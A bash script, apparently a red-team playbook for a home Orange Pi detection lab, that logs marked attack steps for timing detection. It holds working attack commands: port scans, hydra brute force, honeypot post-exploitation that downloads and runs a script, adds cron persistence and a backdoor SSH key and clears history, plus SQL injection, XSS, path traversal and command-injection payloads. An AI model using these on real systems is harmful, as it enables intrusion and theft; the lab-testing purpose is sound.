#!/usr/bin/env bash
# Red-team playbook for the Orange Pi blue-team lab. Run it on Kali, against YOUR OWN Pi only.
#   sudo ./redteam.sh 192.168.50.1            # all phases
#   sudo ./redteam.sh 192.168.50.1 recon web  # only some phases (recon cred honeypot smb web)
# Every test prints a marker line; the log (redteam-<time>.log) can be copied to the Pi and given
# to scorecard.py --playbook-log to measure time-to-detect.
set -u
T=${1:?target IP}; shift
PHASES=${*:-recon cred honeypot smb web}
WEB=${WEB_PORT:-3003}; HP=${HONEYPOT_PORT:-2222}; TEL=${TELNET_PORT:-2323}
LOG=redteam-$(date +%Y%m%d-%H%M%S).log
WL=$(mktemp); printf '%s\n' root admin 123456 password toor raspberry orangepi ubuntu letmein qwerty > "$WL"
UL=$(mktemp); printf '%s\n' root admin pi orangepi ubuntu > "$UL"
mark() { echo "$(date -u +%Y-%m-%dT%H:%M:%SZ) $1 $2" | tee -a "$LOG"; }
need() { command -v "$1" >/dev/null || { echo "missing $1 (sudo apt install $1)"; return 1; }; }

recon() {
  mark T01 "nmap TCP SYN scan (top 1000)";      nmap -sS -T4 -Pn "$T" >/dev/null
  mark T02 "nmap service/version + default scripts"; nmap -sV -sC -T4 -Pn -p 22,80,445,$HP,$WEB "$T" >/dev/null
  mark T03 "nmap Xmas scan";                    nmap -sX -T4 -Pn -p 1-200 "$T" >/dev/null
  mark T04 "nmap NULL scan";                    nmap -sN -T4 -Pn -p 1-200 "$T" >/dev/null
  mark T05 "nmap FIN scan";                     nmap -sF -T4 -Pn -p 1-200 "$T" >/dev/null
  mark T06 "nmap UDP scan (top 100)";           nmap -sU --top-ports 100 -T4 -Pn "$T" >/dev/null
  mark T07 "ICMP ping flood (30 pings)";        ping -c 30 -i 0.2 "$T" >/dev/null
}
cred() {
  need hydra || return
  mark T10 "hydra SSH brute force on honeypot"; hydra -L "$UL" -P "$WL" -s "$HP" -t 4 -f ssh://"$T" >/dev/null 2>&1
  mark T11 "hydra Telnet brute force on honeypot"; hydra -L "$UL" -P "$WL" -s "$TEL" -t 4 telnet://"$T" >/dev/null 2>&1
}
honeypot() {
  need sshpass || return
  mark T12 "interactive login + post-exploitation on honeypot"
  sshpass -p 'admin123' ssh -p "$HP" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@"$T" \
    'uname -a; id; cat /etc/passwd; ifconfig; ps aux; wget http://example.com/bot.sh -O /tmp/bot.sh; chmod +x /tmp/bot.sh; echo "* * * * * /tmp/bot.sh" | crontab -; echo ssh-rsa AAAAB3NzaLAB >> ~/.ssh/authorized_keys; history -c' >/dev/null 2>&1
}
smb() {
  mark T13 "SMB share enumeration (nmap smb scripts + smbclient)"
  nmap -p 445 --script smb-enum-shares,smb-os-discovery -Pn "$T" >/dev/null
  for i in $(seq 1 25); do smbclient -L "//$T" -N >/dev/null 2>&1; done
}
web() {
  local U="http://$T:$WEB"
  mark T20 "nikto web scan";                    need nikto && timeout 240 nikto -h "$U" -maxtime 200 >/dev/null 2>&1
  mark T21 "directory brute force (gobuster)";  need gobuster && gobuster dir -u "$U" -w /usr/share/wordlists/dirb/common.txt -q -t 10 --timeout 5s -b 404 >/dev/null 2>&1
  mark T22 "SQL injection UNION SELECT in URL"; curl -s -o /dev/null "$U/rest/products/search?q=qwert'))%20UNION%20SELECT%20id,email,password,4,5,6,7,8,9%20FROM%20Users--"
  mark T23 "SQL injection login bypass (POST)"; curl -s -o /dev/null -H 'Content-Type: application/json' -d "{\"email\":\"' or 1=1--\",\"password\":\"x\"}" "$U/rest/user/login"
  mark T24 "reflected XSS probe";               curl -s -o /dev/null "$U/rest/products/search?q=<script>alert(1)</script>"
  mark T25 "path traversal";                    curl -s -o /dev/null --path-as-is "$U/ftp/../../../../etc/passwd"
  mark T26 "command injection probe";           curl -s -o /dev/null "$U/api/ping?host=127.0.0.1;id"
  mark T27 "sqlmap automated SQLi";             need sqlmap && timeout 180 sqlmap -u "$U/rest/products/search?q=apple" --batch --level 1 --risk 1 >/dev/null 2>&1
}
mark START "target=$T phases=[$PHASES]"
for p in $PHASES; do $p; done
mark END "done"
rm -f "$WL" "$UL"
echo "Log: $LOG  -> copy to the Pi:  scp $LOG orangepi@$T:~/labs/seclab/"
